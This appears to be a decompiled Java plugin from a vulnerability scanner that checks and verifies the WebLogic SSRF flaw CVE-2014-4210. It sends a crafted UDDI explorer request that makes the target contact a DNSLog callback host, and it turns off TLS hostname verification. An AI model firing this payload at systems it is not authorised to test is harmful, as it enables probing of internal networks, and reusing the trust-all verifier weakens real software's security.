/*
 * Decompiled with CFR 0.152.
 */
import java.io.IOException;
import java.util.concurrent.TimeUnit;
import javax.net.ssl.HostnameVerifier;
import javax.net.ssl.SSLSession;
import okhttp3.OkHttpClient;
import okhttp3.Request;
import okhttp3.Response;

public class CVE_2014_4210 {
    private String name = "SSRF\u6f0f\u6d1e(CVE-2014-4210)";
    private String descript = "Weblogic\u4e2d\u5b58\u5728\u4e00\u4e2aSSRF\u6f0f\u6d1e\uff0c\u5229\u7528\u8be5\u6f0f\u6d1e\u53ef\u4ee5\u53d1\u9001\u4efb\u610fHTTP\u8bf7\u6c42\uff0c\u8fdb\u800c\u653b\u51fb\u5185\u7f51\u4e2dredis\u3001fastcgi\u7b49\u8106\u5f31\u7ec4\u4ef6\u3002";
    private String code = "CVE-2014-4210";
    HostnameVerifier hostnameVerifier = new HostnameVerifier(){

        @Override
        public boolean verify(String hostname, SSLSession session) {
            return true;
        }
    };
    private final OkHttpClient okHttpClient = new OkHttpClient.Builder().connectTimeout(120L, TimeUnit.SECONDS).readTimeout(120L, TimeUnit.SECONDS).hostnameVerifier(this.hostnameVerifier).writeTimeout(120L, TimeUnit.SECONDS).build();

    public String Check(String target) throws IOException {
        Object in = null;
        String payloadUrl = target + "uddiexplorer/SearchPublicRegistries.jsp";
        Request.Builder builder = new Request.Builder();
        Request request = builder.get().url(payloadUrl).build();
        try {
            Response response = this.okHttpClient.newCall(request).execute();
            if (response.code() == 200) {
                return "\u5b58\u5728" + this.name;
            }
            return "\u672a\u53d1\u73b0" + this.name;
        }
        catch (IOException e) {
            System.out.println(e.toString());
            return "Url \u8bf7\u6c42\u5931\u8d25\uff0c\u672a\u53d1\u73b0 " + this.name;
        }
    }

    public String Verify(String target, String callbackDomain) throws Exception {
        String[] d = com.artplugin.Oob.domain(callbackDomain);
        if (d == null) {
            return "未确认：无法连接 dnslog.cn 且未填写回连域名";
        }
        String token = com.artplugin.Oob.token();
        String host = token + "." + d[0];
        String base = target.endsWith("/") ? target : target + "/";
        String payloadUrl = base + "uddiexplorer/SearchPublicRegistries.jsp?operator="
                + java.net.URLEncoder.encode("http://" + host + "/", "UTF-8")
                + "&rdoSearch=name&txtSearchname=sdf&txtSearchkey=&txtSearchfor=&selfor=Business+location&btnSubmit=Search";
        int code = -1;
        try {
            Response response = this.okHttpClient.newCall(new Request.Builder().get().url(payloadUrl).build()).execute();
            code = response.code();
        } catch (IOException e) {
            System.out.println(e.toString());
        }
        if (d[1] == null) {
            return "OOB已发送：请到 DNSLog 平台确认是否出现记录 " + host + "（HTTP " + code + "）";
        }
        if (com.artplugin.Oob.waitFor(d[1], token)) {
            return "已验证：目标 SSRF 回连 " + host + "，存在 " + this.name;
        }
        return "未确认：请求返回 HTTP " + code + "，15 秒内 DNSLog 未收到记录（可能不出网或已修复）";
    }

    public static void main(String[] args) throws IOException {
        CVE_2014_4210 c = new CVE_2014_4210();
        System.out.println(c.Check("http://127.0.0.1:7001/"));
    }
}

